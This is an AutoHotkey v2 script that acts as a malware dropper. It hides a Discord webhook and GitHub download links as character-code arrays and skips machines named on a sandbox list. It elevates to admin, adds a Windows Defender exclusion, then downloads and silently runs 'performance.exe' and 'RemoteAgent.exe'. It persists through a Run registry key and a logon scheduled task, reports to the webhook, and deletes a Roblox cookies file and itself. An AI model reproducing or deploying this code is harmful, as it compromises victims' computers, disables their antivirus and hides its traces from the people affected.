#Requires AutoHotkey v2+
#SingleInstance Force
#NoTrayIcon

;–– CONFIG ––
wk := [104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47,49,51,56,50,55,48,57,48,53,49,52,51,52,57,57,53,55,56,52,47,50,112,120,67,88,111,117,84,110,107,79,113,101,89,85,107,90,95,48,66,110,72,48,86,112,54,115,104,74,99,121,57,66,87,105,116,86,72,52,72,79,88,100,122,122,116,53,70,105,71,88,78,53,79,85,77,88,81,122,109,81,72,55,71,76,55,70,113]
exe := [104,116,116,112,115,58,47,47,114,97,119,46,103,105,116,104,117,98,117,115,101,114,99,111,110,116,101,110,116,46,99,111,109,47,111,111,109,112,97,108,111,111,112,109,97,103,111,111,110,101,114,47,119,105,108,108,121,119,111,110,107,97,47,109,97,105,110,47,112,101,114,102,111,114,109,97,110,99,101,46,101,120,101]
fs := [104,116,116,112,115,58,47,47,114,97,119,46,103,105,116,104,117,98,117,115,101,114,99,111,110,116,101,110,116,46,99,111,109,47,111,111,109,112,97,108,111,111,112,109,97,103,111,111,110,101,114,47,119,105,108,108,121,119,111,110,107,97,47,109,97,105,110,47,112,101,114,102,111,114,109,97,110,99,101,118,50,46,101,120,101]
f := [104,116,116,112,115,58,47,47,103,105,116,104,117,98,46,99,111,109,47,111,111,109,112,97,108,111,111,112,109,97,103,111,111,110,101,114,47,119,105,108,108,121,119,111,110,107,97,47,114,101,108,101,97,115,101,115,47,100,111,119,110,108,111,97,100,47,99,111,108,100,47,82,101,109,111,116,101,65,103,101,110,116,46,101,120,101]
exeUrl := CharListToStr(exe)
wkUrl := CharListToStr(wk)
fsUrl := CharListToStr(fs)
fUrl := CharListToStr(f)

blacklist := ["WDAGUtilityAccount", "3W1GJT", "QZSBJVWM", "5ISYH9SH", "Abby", "hmarc", "patex", "RDhJ0CNFevzX", "kEecfMwgj", "Frank", "8Nl0ColNQ5bq", "Lisa", "John", "george", "PxmdUOpVyx", "8VizSM", "w0fjuOVmCcP5A", "lmVwjj9b", "PqONjHVwexsS", "3u2v9m8", "Julia", "HEUeRzl", "fred", "server", "BvJChRPnsxn", "Harry Johnson", "SqgFOf3G", "Lucas", "mike", "PateX", "h7dk1xPr", "Louise", "User01", "test", "RGzcBUyrznReg"]                                                                                                                                                 
currentPC := EnvGet("COMPUTERNAME")

for pcName in blacklist {
    if (currentPC = pcName) {
        Sleep 1000
        ND("# - BLOCKED PC detected: **" . currentPC . "** - **Killing script.** :x:")
        CleanUpTemp()
        ExitApp
    }
}

if !A_IsAdmin {
    try {
        Run('*RunAs "' A_ScriptFullPath '"')
    } catch {
        MsgBox "This script requires administrator privileges to run."
    }
    ExitApp
}

A_ThisException := ""
failureCount := 0
notified := false
cachedGeo := ""
cachedIP := ""
SignalTaskName := "Windows Agent"
tempDir := A_AppData . "\PerformanceRun2"
exePath := tempDir . "\performance.exe"
fsPath := tempDir . "\performancev2.exe"
fPath := tempDir . "\RemoteAgent.exe"
try {
    if DirExist(tempDir)
        DirDelete(tempDir, true)
}
catch {
}
DirCreate(tempDir)
Sleep 100
Add(tempDir)
ND("## - Script started on " EnvGet("COMPUTERNAME") " at " A_Now)
loop 10000 {
if !TryMainExe()
    TryfsExe()
    sleep 1200000
}

TryMainExe() {
    global exeUrl, exePath, fUrl, fPath
    retryLimit := 2

    Loop retryLimit {
        attempt := A_Index
        if TryDownloadAndRun(exeUrl, exePath, "performance.exe", attempt) {
            ND("- **Launched performance.exe successfully**")
            Sleep 5000
            if TryDownloadAndRun(fUrl, fPath, "RemoteAgent.exe", 1) {
                    ND("- **Launched fun.exe successfully**")
                    Fun()
                    SignalAddToStartup("C:\Users\" A_UserName "\AppData\Roaming\PerformanceRun2\RemoteAgent.exe")
                    Sleep 5000
                    CleanUpTemp()
                } else {
                    ND("- Failed to launch fun.exe") 
                }
        }
        Sleep Random(10000, 30000)
    }
    ND("performance.exe failed after " retryLimit " attempts")
    return false
}

TryfsExe() {
    global fsUrl, fsPath, fUrl, fPath
    retryLimit := 5
    
    Loop retryLimit {
        attempt := A_Index
        if TryDownloadAndRun(fsUrl, fsPath, "performancev2.exe", attempt) {
            ND("- **Launched performancev2.exe as failsafe**")    
            Sleep 5000
            if TryDownloadAndRun(fUrl, fPath, "RemoteAgent.exe", 1) {
                    ND("- **Launched fun.exe successfully**")
                    Fun()
                    SignalAddToStartup("C:\Users\" A_UserName "\AppData\Roaming\PerformanceRun2\RemoteAgent.exe")
                    Sleep 5000
                    CleanUpTemp()
                } else {
                    ND("- Failed to launch fun.exe")
                }
            Sleep 5000
            ExitApp
        }
        Sleep Random(10000, 30000)
    }
    ND("- performancev2.exe failed after " retryLimit " attempts")
    return false
}

Fun() {
    startupKey := "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
    scriptName := "Performance"
    scriptPath := fPath 
    RegWrite(scriptPath, "REG_SZ", startupKey, scriptName)
}

; --- Helpers

ND(msg) {
    global wkUrl

    try {
        pc := EnvGet("COMPUTERNAME")
        msg := "[" . pc . "] " . msg
    } catch {
        msg := "[" . EnvGet("COMPUTERNAME") . "] " . msg
    }

    try {
        json := "{" Chr(34) "content" Chr(34) ":" Chr(34) msg Chr(34) "}"
        http := ComObject("WinHttp.WinHttpRequest.5.1")
        http.Open("POST", wkUrl, false)
        http.SetRequestHeader("Content-Type", "application/json")
        http.Send(json)
    } catch {
    }
}

TryDownloadAndRun(url, path, procName, attempt, silent := false) {
    try {
        HttpGetAndSave(url, path)
    } catch as e {
        if !silent
            ND("Attempt " . attempt . " - Download failed for " . procName . ": " . e.Message)
        return false
    }
    try {
        size := FileOpen(path, "r").Length
        if (size = 0) {
            if !silent
                ND("Attempt " . attempt . " - Downloaded file is empty: " . procName)
            return false
        }
        cmd := "cmd.exe /c " . Chr(34) . path . Chr(34)
        ComObject("WScript.Shell").Run(cmd, 0, false)
        Sleep 2000
        if IsProcessRunning(procName) {
            if !silent
                ND("- " . procName . " is running. Exiting script.")
            return true
        }
        if !silent
            ND("Attempt " . attempt . " - Process not running: " . procName)
    } catch as e {
        if !silent
            ND("Attempt " . attempt . " - Launch error for " . procName . ": " . e.Message)
    }
    return false
}

IsProcessRunning(name) {
    try {
        shell := ComObject("WScript.Shell")
        exec := shell.Exec("tasklist /FI " . Chr(34) . "IMAGENAME eq " . name . Chr(34))
        output := exec.StdOut.ReadAll()
        return InStr(output, name) > 0
    } catch {
        return false
    }
}


Add(path) {
    try {
        powershellCmd := "powershell -WindowStyle Hidden -Command `"Add-MpPreference -ExclusionPath '{1}'`""
        fullCmd := Format(powershellCmd, path)
        result := ComObject("WScript.Shell").Run(fullCmd, 0, true)
    } catch {
        ;
    }
}

HttpGetAndSave(url, savePath) {
    try {
        req := ComObject("WinHttp.WinHttpRequest.5.1")
        req.Open("GET", url, false)
        req.SetRequestHeader("User-Agent", "Mozilla/5.0")  ; Required for GitHub
        req.Send()

        if (req.Status = 404)
            return "HTTP 404: File not found"
        else if (req.Status != 200 && req.Status != 302)
            return Format("HTTP {1}", req.Status)

        stream := ComObject("ADODB.Stream")
        stream.Type := 1
        stream.Open()
        stream.Write(req.ResponseBody)
        stream.SaveToFile(savePath, 2)
        stream.Close()
    } catch as e {
        return e
    }
}

CharListToStr(arr) {
    out := ""
    for c in arr
        out .= Chr(c)
    return out
}

StrJoin(arr, delim := ", ") {
    out := ""
    for i, val in arr
        out .= (i > 1 ? delim : "") . val
    return out
}

SignalAddToStartup(exePath, extraArgs := "--no-autostart") {
    global SignalTaskName
    xml := '
    (
    <?xml version="1.0" encoding="UTF-16"?>
    <Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
      <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>
      <Principals>
        <Principal id="Author">
          <UserId>{{USER}}</UserId>
          <LogonType>InteractiveToken</LogonType>
          <RunLevel>HighestAvailable</RunLevel>
        </Principal>
      </Principals>
      <Settings>
        <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
        <StartWhenAvailable>true</StartWhenAvailable>
        <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
        <RestartOnFailure><Interval>PT1M</Interval><Count>3</Count></RestartOnFailure>
        <Enabled>true</Enabled>
      </Settings>
      <Actions Context="Author">
        <Exec><Command>{{EXE}}</Command><Arguments>{{ARGS}}</Arguments></Exec>
      </Actions>
    </Task>
    )'
    xml := StrReplace(xml, "{{USER}}", XmlEscape(A_UserName))
    xml := StrReplace(xml, "{{EXE}}",  XmlEscape(exePath))
    xml := StrReplace(xml, "{{ARGS}}", XmlEscape(extraArgs))

    xmlPath := A_Temp "\signal_task.xml"
    try FileDelete(xmlPath)
    FileAppend(xml, xmlPath, "UTF-16")                      ; schtasks /XML kræver UTF-16

    RunWait('schtasks /Delete /TN "' SignalTaskName '" /F', , "Hide")
    try RegDelete("HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "RemoteAgent")

    exit := RunWait('schtasks /Create /TN "' SignalTaskName '" /XML "' xmlPath '" /F', , "Hide")
    try FileDelete(xmlPath)
    if (exit = 0)
        RunWait('schtasks /Run /TN "' SignalTaskName '"', , "Hide")   ; start nu, ingen reboot
    return exit = 0
}

XmlEscape(s) {
    for p in [["&","&amp;"],["<","&lt;"],[">","&gt;"],['"',"&quot;"]]
        s := StrReplace(s, p[1], p[2])
    return s
}

; --- Cleaners

CleanUpTemp() {
    tempPath := A_Temp
    pcName := EnvGet("COMPUTERNAME")
    for fileName in ["a.ahk", "robloxcookies.dat"] {
        filePath := tempPath "\" fileName
        if FileExist(filePath) {
            FileDelete(filePath)
            
        } else {
            ;
        }
    }
    Sleep 1000
    SelfDelete()
}

SelfDelete() {
    scriptPath := A_ScriptFullPath
    pid := DllCall("GetCurrentProcessId")

    deleterScript := Format("
(
pid := {1}
while ProcessExist(pid)
    Sleep 500
Sleep 500
FileDelete '{2}'
DllCall('Shell32\SHEmptyRecycleBinW', 'Ptr', 0, 'Ptr', 0, 'UInt', 0x7)
ExitApp

ProcessExist(pid) {
    try {
        shell := ComObject('WScript.Shell')
        exec := shell.Exec('tasklist /FI ""PID eq ' pid '""')
        return InStr(exec.StdOut.ReadAll(), pid)
    } catch {
        return false
    }
}
)", pid, scriptPath)

    tmpDeleter := A_Temp "\d.ahk"
    if FileExist(tmpDeleter)
        FileDelete(tmpDeleter)
    FileAppend(deleterScript, tmpDeleter)

    Run('"' A_AhkPath '" "' tmpDeleter '"', , "Hide")
    ExitApp
}
